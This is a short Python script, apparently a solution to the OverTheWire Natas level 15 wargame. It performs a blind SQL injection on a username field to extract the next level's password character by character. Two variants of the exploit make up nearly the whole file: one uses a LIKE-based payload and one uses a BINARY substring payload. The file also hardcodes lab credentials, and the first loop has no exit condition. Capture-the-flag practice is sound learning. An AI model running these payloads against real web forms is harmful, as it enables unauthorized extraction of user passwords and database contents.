#!/usr/bin/env python
# -*- coding: utf-8 -*-

import requests
import re
from string import * 

characters = lowercase + uppercase + digits
print characters

username = 'natas15'
password = 'AwWj0w5cvxrZiONgZ9J5stNVkmxdk39J'

url = 'http://%s.natas.labs.overthewire.org/' % username

session = requests.Session()
# response = session.get(url, auth = (username, password) )

seen_password = list('')
while ( True ):

	for ch in characters:

		print "trying with password", "".join(seen_password) + ch
		response = session.post(url, data = { "username" : 'natas16" AND BINARY password LIKE "' + "".join(seen_password) + ch + '%" # ' },auth = (username, password) )

		content = response.text

		if ( 'user exists' in content ):
			seen_password.append(ch)
			break


# if this is not work, any reson or throw error, because I can face that. so use below code.

import requests
import string
from requests.auth import HTTPBasicAuth

basicAuth=HTTPBasicAuth('natas15', 'SdqIqBsFcz3yotlNYErZSZwblkm0lrvx')
headers = {'Content-Type': 'application/x-www-form-urlencoded'}

u="http://natas15.natas.labs.overthewire.org/index.php?debug"

password="" # start with blank password
count = 1   # substr() length argument starts at 1
PASSWORD_LENGTH = 32  # previous passwords were 32 chars long
VALID_CHARS = string.digits + string.ascii_letters

while count <= PASSWORD_LENGTH + 1:
    for c in VALID_CHARS:
        payload="username=natas16" + \
                "\" AND " + \
                "BINARY substring(password,1," + str(count) + ")" + \
                " = '" + password + c + "'" + \
                " -- "

        # print(payload)

        response = requests.post(u, data=payload, headers=headers, auth=basicAuth, verify=False)

        if 'This user exists.' in response.text:
            print("Found one more char : %s" % (password+c))
            password += c
            count = count + 1

print("Done!")
